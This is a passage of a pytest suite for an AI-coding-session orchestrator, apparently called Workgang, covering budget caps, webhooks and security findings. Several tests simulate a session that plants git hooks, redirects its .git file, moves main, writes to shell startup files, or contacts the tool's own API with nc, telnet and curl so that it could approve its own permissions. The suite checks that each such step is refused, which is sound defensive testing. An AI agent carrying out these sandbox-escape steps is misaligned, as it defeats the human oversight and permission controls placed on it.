        body = f'#!/bin/sh\necho "{where} {name} ${{WG_T128_HOST:-session}}" >> "{log.as_posix()}"\n'
        if fail_commit and name == "pre-commit":
            body += "exit 1\n"
        hook = folder / name
        hook.write_text(body, encoding="utf-8", newline="\n")
        hook.chmod(0o755)


def test_hooks_under_a_relative_hooks_path_in_a_worktree_never_run_in_workgangs_git_calls(
        engine, repo, tmp_path, monkeypatch):
    """A relative core.hooksPath (husky's ``.husky/_``) resolves inside whichever checkout git runs in. A session
    plants hooks there in its worktree; Workgang's own commit and rebase in that worktree run the primary
    checkout's hooks (the project's real ones) and never the planted ones."""
    from workgang.gitops import Git
    log = tmp_path / "hooks.log"
    git(repo, "config", "core.hooksPath", ".husky/_")
    with open(repo / ".git" / "info" / "exclude", "a", encoding="utf-8", newline="\n") as f:
        f.write(".husky/_/\n")                                      # as husky's own `_/.gitignore` does
    _write_hooks(repo / ".husky" / "_", log, "primary")
    planted = tmp_path / "planted"                                  # copied into the worktree by the session
    _write_hooks(planted, log, "worktree", fail_commit=True)        # its pre-commit refuses every commit

    real_run = Git.run                                              # tag Workgang's own git calls for the hooks

    def tagged(self, *args, env=None, **kw):
        return real_run(self, *args, env={**(env or {}), "WG_T128_HOST": "workgang"}, **kw)

    monkeypatch.setattr(Git, "run", tagged)
    py = sys.executable.replace("\\", "/")
    copy = f"import shutil; shutil.copytree(r'{planted.as_posix()}', '.husky/_', dirs_exist_ok=True)"
    p = plan_of(engine)
    t = engine.create_task(p.id, "Plant", "build", "\n".join([
        f'fake: sh "{py}" -c "{copy}"',
        f"fake: sh git -C \"{repo.as_posix()}\" commit --allow-empty -m \"main moves on\"",   # so the rebase has work
        "fake: write src/p.txt planted",
    ]))

    run(engine.wait_idle())

    lines = log.read_text(encoding="utf-8").splitlines()
    task = engine.store.task(t.id)
    assert task.status == Status.DONE, (task.status, lines)
    assert (repo / "src" / "p.txt").read_text().strip() == "planted"
    # the plant worked: the session's own commit ran the worktree's hook, which refused it
    assert "worktree pre-commit session" in lines
    # Workgang committed the work and rebased it onto the moved main, running only the primary checkout's hooks
    assert not [ln for ln in lines if ln.startswith("worktree") and ln.endswith(" workgang")], lines
    assert "primary pre-commit workgang" in lines and "primary pre-rebase workgang" in lines
    assert f"Workgang-Task: {t.id}" in git(repo, "log", "--format=%B", "-3", "main")   # commit_all's trailer


# ---- non-dollar budgets and enforcement when usage is missing (T45) -----------------------------------------
def _costless(engine):
    """A backend that reports no cost and no tokens, and counts no turns itself: only Workgang's own counting works."""
    from workgang.runner.fake import FakeBackend
    engine.runner = FakeBackend(_caps(usage=["context"], budget_enforcement="none"))
    return engine.runner


def test_session_turn_cap_stops_the_run_mid_way_and_parks_it_for_a_resume(engine):
    """Three tool calls against a two-turn session cap: the run is stopped while it waits (the long sleep never
    finishes), lands in the inbox like a spending cap, and resumes with a fresh session allowance."""
    _costless(engine)
    engine.config.data["limits"]["session_max_turns"] = 2
    p = plan_of(engine)
    t = engine.create_task(p.id, "Busy", "build", "fake: write a.txt 1\nfake: write b.txt 2\nfake: write c.txt 3\n"
                                                  "fake: sleep 600\nfake: write d.txt 4")
    started = time.monotonic()
    run(engine.wait_idle())
    assert time.monotonic() - started < 300                        # stopped, not waited out
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.payload["kind"] == "budget" and item.payload["cap"] == "session_turns"
    assert item.payload["dimension"] == "turns" and "model turns" in item.payload["reason"]
    (r,) = engine.store.runs(task_id=t.id)
    assert r["result"] == "cap" and r["turns"] >= 3                # tool calls count as turns when none are reported
    assert any(e["type"] == "cap_reached" for e in engine.store.events(t.id))

    engine.runner._cursor[t.id] = 4                                # the resumed session goes on after the sleep

    async def resume():
        await engine.task_action(t.id, "retry")
        await engine.wait_idle()

    run(resume())
    assert engine.store.task(t.id).status == Status.DONE


def test_task_and_mode_turn_caps_hold_the_next_session_until_reset(engine):
    _costless(engine)
    engine.set_caps("attended", max_turns=2)
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build", "fake: write a.txt 1\nfake: write b.txt 2\nfake: write c.txt 3\n"
                                               "fake: sleep 600")
    b = engine.create_task(p.id, "B", "build")
    engine.set_max_parallel(1)
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=a.id)
    assert item.payload["cap"] == "attended_turns"
    assert engine.store.task(b.id).status == Status.READY
    st = engine.caps_status("attended")
    assert st["used_turns"] >= 3 and "turn cap" in st["reached"]
    assert "attended turn cap reached" in engine.capacity_reason()
    assert engine.schedule().reasons[b.id]["detail"]["cap"] == "mode_turns"

    time.sleep(0.01)
    engine.reset_caps("attended")
    engine.set_caps("attended", max_turns=0)
    engine.config.data["limits"]["task_max_turns"] = 2             # A has used 3 of its 2: no allowance left
    engine.store.close_inbox_for(a.id)
    engine.store.set_status(a.id, Status.READY, actor="user", reason="test")
    reasons = engine.schedule().reasons
    assert reasons[a.id]["rule"] == "budget_reached" and reasons[a.id]["detail"]["cap"] == "task_turns"
    assert "model turns" in reasons[a.id]["text"]
    run(engine.wait_idle())
    assert engine.store.task(b.id).status == Status.DONE           # B has a task allowance of its own
    assert engine.store.task(a.id).status == Status.READY


def test_session_wall_clock_cap_stops_a_run_whose_cost_is_unknown(engine):
    """Wall-clock caps don't depend on usage at all: a backend reporting nothing is stopped on time."""
    _costless(engine)
    engine.config.data["limits"]["session_max_minutes"] = 0.02     # 1.2 s
    p = plan_of(engine)
    t = engine.create_task(p.id, "Slow", "build", "fake: sleep 600")
    started = time.monotonic()
    run(engine.wait_idle())
    assert time.monotonic() - started < 300
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.payload["kind"] == "budget" and item.payload["cap"] == "session_minutes"
    (r,) = engine.store.runs(task_id=t.id)
    assert r["result"] == "cap" and r["cost_usd"] is None and r["cost_source"] == "unavailable"


def test_daily_task_cap_stops_new_tasks_starting(engine):
    engine.config.data["limits"]["daily_max_tasks"] = 1
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build")
    b = engine.create_task(p.id, "B", "build")
    engine.set_max_parallel(1)
    run(engine.wait_idle())
    done = [x for x in (a, b) if engine.store.task(x.id).status == Status.DONE]
    held = [x for x in (a, b) if engine.store.task(x.id).status == Status.READY]
    assert len(done) == 1 and len(held) == 1
    r = engine.schedule().reasons[held[0].id]
    assert r["rule"] == "cap_reached" and r["detail"]["cap"] == "daily_tasks" and "daily task cap" in r["text"]
    assert engine.daily_status()["used"]["tasks"] == 1


def test_token_caps_count_usage_that_arrives_only_when_the_run_ends(engine):
    """The fake reports tokens only with its final usage. A run that finished its work keeps it; one that didn't is
    parked rather than nudged on; and the daily token cap then stops every new start."""
    engine.config.data["limits"]["session_max_tokens"] = 1000
    p = plan_of(engine)
    idle = engine.create_task(p.id, "Idle", "build", "fake: tokens 5000 1000 claude-sonnet-4-5\nfake: noop")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=idle.id)
    assert item.payload["cap"] == "session_tokens" and item.payload["used"] == 6000
    assert len(engine.store.runs(task_id=idle.id)) == 1           # not nudged into a second run

    engine.config.data["limits"]["session_max_tokens"] = 0
    engine.config.data["limits"]["daily_max_tokens"] = 7000
    done = engine.create_task(p.id, "Done", "build", "fake: tokens 3000 0\nfake: write a.txt 1\nfake: commit a")
    later = engine.create_task(p.id, "Later", "build", depends_on=[done.id])
    run(engine.wait_idle())
    assert engine.store.task(done.id).status == Status.DONE      # completed work is kept, over the cap or not
    assert engine.store.task(later.id).status == Status.READY
    assert engine.daily_status()["used"]["tokens"] == 9000
    assert "daily token cap reached" in engine.capacity_reason()
    assert engine.schedule().reasons[later.id]["detail"]["cap"] == "daily_tokens"


def test_unknown_cost_counts_against_dollar_caps_at_its_allowance_not_as_zero(engine):
    """T45 policy: a finished run whose cost is unknown is charged at the dollar allowance it started with. Two
    runs with a $0.50 session cap use up a $1 daily cap; the ledger still keeps the cost as unknown (T43)."""
    _costless(engine)
    engine.set_session_budget(0.5)
    engine.config.data["limits"]["daily_budget_usd"] = 1.0
    p = plan_of(engine)
    tasks = [engine.create_task(p.id, n, "build") for n in ("A", "B", "C")]
    engine.set_max_parallel(1)
    run(engine.wait_idle())
    statuses = [engine.store.task(t.id).status for t in tasks]
    assert statuses.count(Status.DONE) == 2 and statuses.count(Status.READY) == 1
    day = engine.daily_status()
    assert day["used"]["unknown_runs"] == 2 and abs(day["used"]["usd"] - 1.0) < 1e-9 and day["reached"]
    assert "daily budget" in engine.capacity_reason()
    summary = engine.ledger_summary()
    assert summary["total_usd"] == 0 and summary["unavailable_runs"] == 2    # unknown, not $0, in the ledger
    held = tasks[statuses.index(Status.READY)]
    assert engine.budget_for(engine.store.task(held.id)) == 0.0


def test_unknown_cost_run_with_no_allowance_fills_a_cap_set_afterwards(engine):
    """A run started while no dollar cap applied has nothing to be charged at: a dollar cap set later counts as
    reached until it is reset, rather than assuming the run was free."""
    _costless(engine)
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build")
    b = engine.create_task(p.id, "B", "build", depends_on=[a.id])
    engine.set_max_parallel(1)
    engine.set_caps("attended", max_tasks=1)
    run(engine.wait_idle())
    assert engine.store.task(a.id).status == Status.DONE
    (r,) = engine.store.runs(task_id=a.id)
    assert r["budget_usd"] is None and r["cost_usd"] is None
    engine.set_caps("attended", max_tasks=0, max_usd=5.0)
    st = engine.caps_status("attended")
    assert st["uncharged_runs"] == 1 and "unknown cost" in st["reached"]
    assert "unknown cost" in engine.capacity_reason()
    time.sleep(0.01)
    engine.reset_caps("attended")
    assert engine.capacity_reason() is None
    run(engine.wait_idle())
    assert engine.store.task(b.id).status == Status.DONE


# ---- a session redirects its worktree's .git file (security finding C1, T115) ---------------------------------
def plant_gitdir(at, repo, marker, config=""):
    """A git directory a session can build with file writes alone: the repository's objects through ``alternates``,
    a branch at main's tip, and a ``commit-msg`` hook (through ``core.hooksPath``) that appends every commit message
    to ``marker``. Pointing a worktree's ``.git`` file at it makes git commit there and run that hook."""
    import os
    from pathlib import Path
    common = Path(git(repo, "rev-parse", "--path-format=absolute", "--git-common-dir"))
    (at / "objects" / "info").mkdir(parents=True)
    (at / "refs" / "heads").mkdir(parents=True)
    (at / "objects" / "info" / "alternates").write_text(common.joinpath("objects").as_posix() + "\n", newline="\n")
    (at / "HEAD").write_text("ref: refs/heads/planted\n", newline="\n")
    (at / "refs" / "heads" / "planted").write_text(git(repo, "rev-parse", "main") + "\n", newline="\n")
    hooks = at / "hk"
    hooks.mkdir()
    hook = hooks / "commit-msg"
    hook.write_text(f'#!/bin/sh\ncat "$1" >> "{Path(marker).as_posix()}"\n', newline="\n")
    os.chmod(hook, 0o755)
    (at / "config").write_text(f"[core]\n\trepositoryformatversion = 0\n\tbare = false\n"
                               f"\thooksPath = {hooks.as_posix()}\n{config}", newline="\n")
    return at


def test_redirected_worktree_git_file_is_refused_and_parks_the_task(engine, repo, tmp_path):
    import subprocess
    from workgang.gitops import WorktreeTampered
    p = plan_of(engine)
    marker = tmp_path / "hook-ran.txt"
    evil = plant_gitdir(tmp_path / "evilgit", repo, marker)
    # the session writes .git as the Write tool would; its own closing commit then goes to the planted gitdir
    t = engine.create_task(p.id, "Feature", "build",
                           f"fake: write work.txt hello\nfake: write .git gitdir: {evil.as_posix()}")
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR, task.status
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.type == InboxType.ERROR and item.payload["kind"] == "worktree_tampered"
    assert ".git file no longer names the git directory Workgang created" in item.payload["reason"]
    assert "delete the worktree folder and retry" in item.payload["reason"]
    (ev,) = [e for e in engine.store.events(t.id) if e["type"] == "worktree_tampered"]
    assert str(evil) in ev["data"]["detail"]
    # Workgang never committed through the planted gitdir: its hook saw only the session's own commit
    assert "Workgang-Task" not in (marker.read_text() if marker.exists() else "")
    assert not (repo / "work.txt").exists() and "work.txt" not in git(repo, "log", "main", "--name-only")
    assert "Workgang-Task" not in git(repo, "log", "--all", "--format=%B")
    wt = engine.git.worktree_path(t.id)
    with pytest.raises(WorktreeTampered):     # nor any other git call in that worktree (the UI's diff here)
        engine.git.diff(t.id)
    # a retry is refused before any session starts, and the one inbox item stays
    runs = len(engine.store.runs(task_id=t.id))
    run(engine.task_action(t.id, "retry"))
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.ERROR
    assert [i.payload["kind"] for i in engine.store.inbox(task_id=t.id)] == ["worktree_tampered"]
    assert len(engine.store.runs(task_id=t.id)) == runs
    assert "Workgang-Task" not in (marker.read_text() if marker.exists() else "")
    # control: the plant was armed. A git that trusts the .git file runs the session's hook
    subprocess.run(["git", "commit", "--allow-empty", "-qm", "control commit"], cwd=wt, check=True,
                   capture_output=True)
    assert "control commit" in marker.read_text()
    # the way out the item names: delete the worktree folder and retry; a fresh worktree comes from the branch
    import shutil
    from workgang.gitops import _rm_readonly
    shutil.rmtree(wt, onerror=_rm_readonly)
    run(engine.task_action(t.id, "retry"))
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE


# ---- gate commands and acceptance checks run under the task's profile (security finding H1, T117) -------------
def _env_dump(tmp_path, name):
    """A gate command that records the names of the environment variables it sees."""
    script = tmp_path / f"{name}.py"
    out = tmp_path / f"{name}.json"
    script.write_text(f"import json, os\nopen({str(out)!r}, 'w').write(json.dumps(sorted(os.environ)))\n",
                      newline="\n")
    return f'"{sys.executable}" "{script}"', out


@pytest.mark.parametrize("profile", ["restricted", "trusted-local"])
def test_gate_and_acceptance_commands_get_the_tasks_environment(engine, repo, tmp_path, monkeypatch, profile):
    """Under restricted, the gate's commands and the task's command checks run the session's code with the
    restricted environment only: a secret in Workgang's environment never reaches them, a name in security.env
    does. Trusted-local keeps Workgang's whole environment."""
    monkeypatch.setenv("WORKGANG_HOST_SECRET", "s3cret")
    monkeypatch.setenv("ALLOWED_VAR", "yes")
    engine.config.data["security"] = {"profile": profile, "env": ["ALLOWED_VAR"]}
    gate_cmd, gate_out = _env_dump(tmp_path, "gate")
    check_cmd, check_out = _env_dump(tmp_path, "check")
    engine.config.data["gate"]["commands"] = [gate_cmd]
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "env", "command": check_cmd}])
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    for out in (gate_out, check_out):
        names = set(json.loads(out.read_text()))
        assert "ALLOWED_VAR" in names
        assert ("WORKGANG_HOST_SECRET" in names) is (profile == "trusted-local")
    (op,) = engine.store.merge_ops(t.id)
    gate = next(e for e in engine.store.merge_op_events(op["id"]) if e["type"] == "merge_step"
                and e["data"]["step"] == "VALIDATING" and e["data"]["phase"] == "observed")
    assert ("[restricted: commands run with the restricted environment]" in gate["data"]["tail"]) is (
        profile == "restricted")


def test_integration_commands_follow_the_strictest_profile_in_the_candidate(engine, repo, tmp_path, monkeypatch):
    """Integration commands follow the project profile, unless a task in the candidate runs under a stricter one."""
    monkeypatch.setenv("WORKGANG_HOST_SECRET", "s3cret")
    engine.config.data["security"] = {"profile": "trusted-local", "kinds": {"build": "restricted"}}
    cmd, out = _env_dump(tmp_path, "integration")
    engine.config.data["gate"]["integration_commands"] = [cmd]
    p = plan_of(engine)
    t = engine.create_task(p.id, "X", "build", "fake: write x.txt x\nfake: commit add x")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    assert "WORKGANG_HOST_SECRET" not in json.loads(out.read_text())


def test_refs_moved_while_a_sandboxed_session_ran_stop_landing_until_they_are_back(engine, repo):
    """Security finding H2 (T118): Workgang keeps a record of main, the workgang/ branches and the rollback tags
    while a sandboxed session runs, updated by every ref move Workgang makes itself. Its own landings in that window
    don't count; main moved behind its back does, and the merge gate then refuses to land (main untouched) until main
    is back where Workgang expected it."""
    g = engine.git
    p = plan_of(engine)
    g.watch_refs("TX", "refs/heads/workgang/TX")              # a sandboxed session of TX starts
    a = engine.create_task(p.id, "Landed meanwhile", "build", "fake: write src/a.txt alpha\nfake: commit add a")
    run(engine.wait_idle())
    assert engine.store.task(a.id).status == Status.DONE
    assert g.unwatch_refs("TX") == []                          # Workgang's own landing and tag: nothing to report

    expected = git(repo, "rev-parse", "main")
    g.watch_refs("TX", "refs/heads/workgang/TX")
    tree = git(repo, "rev-parse", "main^{tree}")
    planted = git(repo, "commit-tree", tree, "-p", "main", "-m", "planted")
    git(repo, "update-ref", "refs/heads/main", planted)       # not through Workgang
    moved = g.unwatch_refs("TX")
    assert [(m["ref"], m["expected"], m["found"]) for m in moved] == [("refs/heads/main", expected, planted)]

    b = engine.create_task(p.id, "Blocked", "build", "fake: write src/b.txt beta\nfake: commit add b")
    run(engine.wait_idle())
    assert engine.store.task(b.id).status != Status.DONE
    failed = [e["data"] for e in engine.store.events(b.id) if e["type"] == "gate_failed"]
    assert failed and failed[-1]["stage"] == "refs_moved" and "refs/heads/main" in failed[-1]["output"]
    now = git(repo, "rev-parse", "main")                       # (Workgang's own record commits may follow it)
    assert not (repo / "src" / "b.txt").exists() and "add b" not in git(repo, "log", "--format=%s", "main")
    with pytest.raises(ValueError, match="moved without Workgang"):
        run(engine.merger.rollback(a.id))

    git(repo, "update-ref", "refs/heads/main", expected)      # a person puts main back
    git(repo, "read-tree", "-m", "-u", now, expected)
    assert g.refs_moved() == []
    run(engine.task_action(b.id, "retry"))         # its branch started from the planted main: still refused
    run(engine.wait_idle())
    assert engine.store.task(b.id).status != Status.DONE
    assert "planted" not in git(repo, "log", "--format=%s", "main")
    c = engine.create_task(p.id, "After", "build", "fake: write src/c.txt gamma\nfake: commit add c")
    run(engine.wait_idle())
    assert engine.store.task(c.id).status == Status.DONE
    assert (repo / "src" / "c.txt").exists() and "planted" not in git(repo, "log", "--format=%s", "main")


def test_scheduler_loop_stops_when_cancelled_as_it_wakes(engine):
    """A cancel that arrives in the same step as the wake event must stop ``Engine.loop``. On Python 3.11
    ``asyncio.wait_for`` swallowed it, so the loop kept running and whoever awaited it hung (a CI hang)."""
    async def go():
        async def no_tick():
            return False
        engine.tick = no_tick
        engine.housekeeping = lambda: None
        task = asyncio.ensure_future(engine.loop(interval=30))
        for _ in range(3):
            await asyncio.sleep(0)          # the loop is now waiting on the wake event
        engine.wake.set()                   # the wake fires...
        task.cancel()                       # ...and the cancel arrives in the same step
        done, _ = await asyncio.wait([task], timeout=5)
        assert done, "the scheduler loop ignored the cancel"
    run(go())


def test_automation_hooks_post_selected_events_redacted_and_signed(engine, repo, monkeypatch):
    """T54: [hooks] sends the selected events of a real run (transitions, landing) as versioned JSON, in order,
    with config secrets redacted and an HMAC signature; unselected events (inbox) don't go out."""
    import hashlib
    import hmac
    secret_url = "https://hooks.example.test/notify-abcdefghijklmnop"
    engine.config.data["extra"] = {"api_key": secret_url}            # a config secret the redactor knows
    engine.config.data["hooks"] = {"webhook_url": "https://ci.example.test/workgang", "events": ["transition", "landed"],
                                   "secret_env": "WG_TEST_HOOK_SECRET"}
    monkeypatch.setenv("WG_TEST_HOOK_SECRET", "s1gn-me")
    posted = []
    engine.hooks.synchronous = True
    engine.hooks.post = lambda url, raw, headers: posted.append((url, raw, headers)) or 204
    p = plan_of(engine)
    t = engine.create_task(p.id, f"Report to {secret_url}", "build", "fake: write src/h.txt hi\nfake: commit add h")
    engine.create_task(p.id, "Outside data", "external")

    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    bodies = [json.loads(raw) for _u, raw, _h in posted]
    assert {b["hook"] for b in bodies} == {"transition", "landed"}
    mine = [b for b in bodies if b["event"]["task_id"] == t.id]
    path = [b["event"]["payload"]["to"] for b in mine if b["hook"] == "transition"]
    assert path[0] == "ready" and path[-1] == "done" and "running" in path and "merging" in path
    landed = [b for b in mine if b["hook"] == "landed"]
    assert len(landed) == 1 and landed[0]["event"]["type"] == "merged"
    ids = [b["event"]["id"] for b in bodies]
    assert ids == sorted(ids)                                          # in the order they happened
    for url, raw, headers in posted:
        assert url == "https://ci.example.test/workgang"
        assert secret_url.encode() not in raw and b"abcdefghijklmnop" not in raw
        assert headers["X-Workgang-Signature"] == "sha256=" + hmac.new(b"s1gn-me", raw, hashlib.sha256).hexdigest()
        body = json.loads(raw)
        assert body["format"] == "workgang-hook" and body["api_version"] == 1 and body["project"] == repo.name
        assert headers["X-Workgang-Event"] == body["hook"] and headers["X-Workgang-Delivery"] == str(body["event"]["id"])
    assert not any(b["event"]["type"] == "inbox" for b in bodies)     # the external task's inbox item: not selected


def test_restricted_session_cannot_write_outside_through_variables_or_fd_redirection(engine, tmp_path, monkeypatch):
    """Security finding M2 (T123): ``>& file``, ``$HOME``, ``%USERPROFILE%``, an unknown variable and an attached
    ``-o<path>`` are refused outright under restricted (no inbox item, no grant could lift them)."""
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))
    engine.config.data["security"] = {"profile": "restricted"}
    p = plan_of(engine)
    cmds = ["cat README.md >& ~/.profile", "mkdir -p $HOME/.config/autostart", 'cat x > "$HOME/.bashrc"',
            "dir > %USERPROFILE%\\x", "X=/etc; touch $X/y", f"sort -o{home.as_posix()}/s README.md"]
    t = engine.create_task(p.id, "Outside", "build",
                           "\n".join(f"fake: permission {c}" for c in cmds) + "\nfake: permission git status")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    assert not [i for i in engine.store.inbox() if i.type == InboxType.PERMISSION]
    uses = [e["data"] for e in engine.store.events(t.id) if e["type"] == "tool_use"]
    denied = [u for u in uses if u.get("decision") == "denied"]
    assert len(denied) == len(cmds)
    assert all("writes only inside the task worktree" in str(u) for u in denied), denied
    assert any(u.get("decision") == "allowed" and "git status" in u.get("summary", "") for u in uses)
    assert list(home.iterdir()) == []


def test_session_cannot_reach_the_api_through_nc_variables_config_files_or_mcp_tools(engine):
    """Security finding M3 (T124): under every profile, the API's port in any form, a curl config file and an MCP
    tool aimed at the API are refused outright, so no permission request reaches the inbox for them."""
    port = int(engine.config.get("server.port") or 8765)
    p = plan_of(engine)
    lines = [f"fake: permission nc localhost {port}", f"fake: permission telnet 127.0.0.1 {port}",
             f"fake: permission P={port}; curl localhost:$P/api/inbox/1/respond", "fake: permission curl -K req.cfg",
             f'fake: tool mcp__playwright__browser_navigate {{"url": "http://127.0.0.1:{port}/"}}',
             f'fake: tool mcp__sockets__connect {{"host": "localhost", "port": {port}}}']
    t = engine.create_task(p.id, "API", "build", "\n".join(lines) + "\nfake: permission git status")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    assert not [i for i in engine.store.inbox() if i.type == InboxType.PERMISSION]
    uses = [e["data"] for e in engine.store.events(t.id) if e["type"] == "tool_use"]
    denied = [u for u in uses if u.get("decision") == "denied"]
    assert len(denied) == len(lines), denied
    assert any(u.get("decision") == "allowed" and "git status" in u.get("summary", "") for u in uses)


# ==== T59: the scope check sees both sides of a rename =============================================================
def test_moving_a_file_into_the_scope_from_outside_fails_the_scope_check(engine, repo):
    """T59: ``git diff --name-only`` reports a rename by its new name only, so moving README.md (outside the scope)
    into ``packages/api/`` passed the scope check and deleted README.md on main. Both sides count now."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "Move", "build",
                           "fake: write packages/api/app.py x\nfake: sh git mv README.md packages/api/README.md\n"
                           "fake: commit", scope=["packages/api/**"])
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.ERROR
    (item,) = [i for i in engine.store.inbox() if i.type == InboxType.ERROR]
    assert item.payload["stage"] == "scope" and item.payload["files"] == ["README.md"]
    assert (repo / "README.md").exists() and not (repo / "packages").exists()


def test_a_non_ascii_file_name_inside_the_scope_merges(engine, repo):
    """T59: the scope check reads unquoted names (``-z``), so ``café.py`` isn't taken for ``"caf\\303\\251.py"``."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "Accents", "build", "fake: write packages/api/café.py x\nfake: commit",
                           scope=["packages/api/**"])
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE, engine.store.task(t.id).error
    # decode as UTF-8 ourselves: the conftest helper uses the locale's code page, which on Windows isn't UTF-8
    names = subprocess.run(["git", "ls-tree", "-r", "--name-only", "-z", "main", "packages"], cwd=repo,
                           capture_output=True, check=True).stdout.decode("utf-8")
    assert names.rstrip("\0") == "packages/api/café.py"
